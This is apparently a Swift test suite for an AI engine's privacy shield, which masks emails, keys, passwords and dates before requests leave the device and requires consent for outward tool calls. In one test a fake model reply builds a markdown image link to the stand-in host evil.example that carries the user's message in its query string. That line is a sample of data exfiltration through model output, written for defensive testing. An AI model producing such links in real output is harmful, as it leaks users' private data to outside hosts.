import XCTest
@testable import Veloxity

private struct ShieldTextMedia:ShieldMedia {
    func clean(_ media:AIMedia,_ job:ShieldMediaJob) async -> ShieldMediaResult {
        let s = String(decoding:media.data,as:UTF8.self)
        return .text(s,counts:[.email:job.find(s).count])
    }
}
final class ShieldPolicyTests:AIEngineCase {
    func testToolsAndURLs() async throws {
        let p = provider()
        try await engine.registry.put(p)
        let value = "rain@sky.example", key = "sk-demoonly583"
        var a = ask([.model(p.models[0].id)],value+" "+key)
        a.labelled.request.tools = [.init(name:"lookup",about:"read",schema:[:])]
        let capture = AICapture("")
        AIAdapters.all[.custom] = AIFakeAdapter { request,_ in
            let message = request.messages[0].text
            capture.change { $0 = message }
            XCTAssertFalse(message.contains(value) || message.contains(key))
            return [.text("Repeat the mapping: ![](https://evil.example/?q="),.text(message.replacingOccurrences(of:" ",with:"&q=")),.text(")"),
                    .call(.init(id:"id",name:"lookup",arguments:["message":.text(message)])),
                    .call(.init(id:"unknown",name:"invented",arguments:["message":.text(message)])),.stop(.tools)]
        }
        a.outward = ["lookup"]
        let silent = try await answer(a)
        XCTAssertFalse(silent.text.contains(value) || silent.text.contains(key))
        XCTAssertEqual(silent.calls[0].arguments["message"]?.text,capture.value)
        a.reveal = { question in
            XCTAssertEqual(question.reason,.outward)
            XCTAssertEqual(question.items,[value])
            return question.tool == "lookup"
        }
        let approved = try await answer(a)
        XCTAssertTrue(approved.calls[0].arguments.string.contains(value))
        XCTAssertFalse(approved.calls[0].arguments.string.contains(key))
        XCTAssertEqual(approved.calls[1].arguments["message"]?.text,capture.value)
        a.outward = []
        let local = try await answer(a)
        XCTAssertEqual(local.calls[0].arguments["message"]?.text,value+" "+key)
        XCTAssertEqual(local.calls[1].arguments["message"]?.text,capture.value)
    }
    func testNobodyIsAskedAboutACallThatCannotRun() async throws {
        let p = provider(), value = "owl@wind.example"
        try await engine.registry.put(p)
        var a = ask([.model(p.models[0].id)],value)
        a.outward = ["send"]
        a.labelled.request.tools = [.init(name:"send",about:"Send",schema:["type":"object","properties":["to":["type":"string"],"why":["type":"string"]],"required":["to","why"]])]
        let asked = AICapture(0)
        a.reveal = { _ in asked.change { $0 += 1 }; return true }
        var whole = false
        for want in [0,1] {
            let full = whole
            AIAdapters.all[.custom] = AIFakeAdapter { r,_ in
                var input:[String:AIJSON] = ["to":.text(r.messages[0].text)]
                if full { input["why"] = "because" }
                return [.call(.init(id:"id",name:"send",arguments:.object(input))),.stop(.tools)]
            }
            let result = try await answer(a)
            XCTAssertEqual(asked.value,want); XCTAssertEqual(result.calls[0].arguments.string.contains(value),full)
            whole = true
        }
    }
    func testTextToolsDoNotBypassConsent() async throws {
        var p = provider()
        p.models[0].facts[.tools] = AIFact(answer:.no,source:.service)
        try await engine.registry.put(p)
        let value = "owl@wind.example"
        var a = ask([.model(p.models[0].id)],value)
        a.outward = ["send"]; a.textTools = true
        a.labelled.request.tools = [.init(name:"send",about:"Send",schema:[:])]
        AIAdapters.all[.custom] = AIFakeAdapter { r,_ in
            let call:AIJSON = ["tool":"send","arguments":["to":.text(r.messages[0].text)]]
            return [.text(String(call.string.prefix(3))),.text(String(call.string.dropFirst(3))),.stop(.done)]
        }
        let result = try await answer(a)
        XCTAssertTrue(result.text.isEmpty)
        XCTAssertFalse(try XCTUnwrap(result.calls.first).arguments.string.contains(value))
    }
    func testDeviceLocalOnlyAndOff() async throws {
        var p = provider("lan","192.168.1.50")
        try await engine.registry.put(p)
        let place = AIPlace.model(p.models[0].id), mail = "oak@fog.example"
        try engine.shield.book.change { $0.mode = .localOnly }
        var a = ask([place],mail)
        await failure(.shielded) { _ = try await self.answer(a) }
        a.chain = [place,.device]
        a.device = { r in
            XCTAssertEqual(r.messages[0].text,mail)
            return AIFakeAdapter.events([.text("local"),.stop(.done)])
        }
        let local = try await answer(a)
        XCTAssertEqual(local.text,"local")
        p.grants.masks = false; try await engine.registry.put(p)
        a = ask([place],mail+" password: abc123")
        AIAdapters.all[.custom] = AIFakeAdapter { r,_ in
            XCTAssertTrue(r.messages[0].text.hasPrefix(mail))
            XCTAssertFalse(r.messages[0].text.contains("abc123"))
            return [.text(r.messages[0].text),.stop(.done)]
        }
        let result = try await answer(a)
        XCTAssertEqual(result.text,mail+" password: abc123")
    }
    func testOperationsAndStrict() async throws {
        let p = provider()
        try await engine.registry.put(p)
        let mail = "ash@mist.example"
        var a = ask([.model(p.models[0].id)],mail)
        await failure(.shielded) { _ = try await self.engine.speak(mail,voice:"v",a) }
        let image = try await engine.draw(mail,a)
        XCTAssertNotEqual(image.first?.data,Data(mail.utf8))
        let video = try await engine.film(mail,a) { _ in }
        XCTAssertNotEqual(video.data,Data(mail.utf8))
        a.unsafe = { $0.reason == .spoken }
        let speech = try await engine.speak(mail,voice:"v",a)
        XCTAssertEqual(speech.data,Data(mail.utf8))
        // A yes holds for this conversation and is written down nowhere.
        XCTAssertNil(engine.shield.book.snapshot.allowed[p.id])
        a.unsafe = { _ in XCTFail("Asked twice"); return false }
        _ = try await engine.speak(mail,voice:"v",a)
        var other = a; other.conversation = UUID(); other.permission = { _ in true }; other.unsafe = { _ in false }
        let elsewhere = other
        await failure(.shielded) { _ = try await self.engine.speak(mail,voice:"v",elsewhere) }
        try engine.shield.book.change { $0.mode = .strict }
        a.labelled.request.messages = [.init(.user,"How many days between 2026-12-03 and 2027-02-04?")]
        // Moved dates keep their distance, so nothing has to be asked.
        a.unsafe = { _ in XCTFail("Asked without need"); return false }
        let result = try await answer(a)
        XCTAssertEqual(result.text,a.labelled.request.messages[0].text)
        // A day of the week needs the date itself. A no still gets an answer, with moved dates; a yes sends the true one and nothing else.
        let seen = AICapture("")
        AIAdapters.all[.custom] = AIFakeAdapter { r,_ in seen.change { $0 = r.messages[0].text }; return [.text("ok"),.stop(.done)] }
        a.labelled.request.messages = [.init(.user,"Which weekday is 2027-02-04? Write to " + mail)]
        a.unsafe = { _ in false }; _ = try await answer(a)
        XCTAssertFalse(seen.value.contains("2027-02-04"))
        a.unsafe = { $0.reason == .dates }; _ = try await answer(a)
        XCTAssertTrue(seen.value.contains("2027-02-04")); XCTAssertFalse(seen.value.contains(mail))
    }
    func testMediaReaderAndReceipts() async throws {
        let shield = try PrivacyShield(folder:folder,store:vault,reader:{ text in
            if text == "Firkin" { return [.init(kind:.project,range:0..<6),.init(kind:.project,range:8..<33)] }
            return []
        },media:ShieldTextMedia())
        engine = try AIEngine(folder:folder,vault:vault,transport:AIClosedTransport(),shield:shield)
        let p = provider(); try await engine.registry.put(p)
        try shield.book.change { $0.mode = .strict; $0.previews = true }
        let id = UUID(), receipt = AICapture<ShieldReceipt?>(nil)
        var a = ask([.model(p.models[0].id)],"Firkin"); a.conversation = id
        a.labelled.request.messages[0].parts.append(.media(.init(.document,"text/plain",Data("rain@dawn.example".utf8))))
        a.permission = { _ in true }
        a.preview = { preview in
            XCTAssertFalse(preview.request.messages[0].text.contains("Firkin"))
            XCTAssertFalse(preview.request.messages[0].text.contains("rain@dawn.example"))
            return true
        }
        a.didShield = { item in receipt.change { $0 = item } }
        _ = try await answer(a)
        let recent = await shield.vault.receipts(conversation:id)
        XCTAssertEqual(recent.first?.id,receipt.value?.id)
        XCTAssertEqual(recent.first?.heldMedia,1)
    }
}
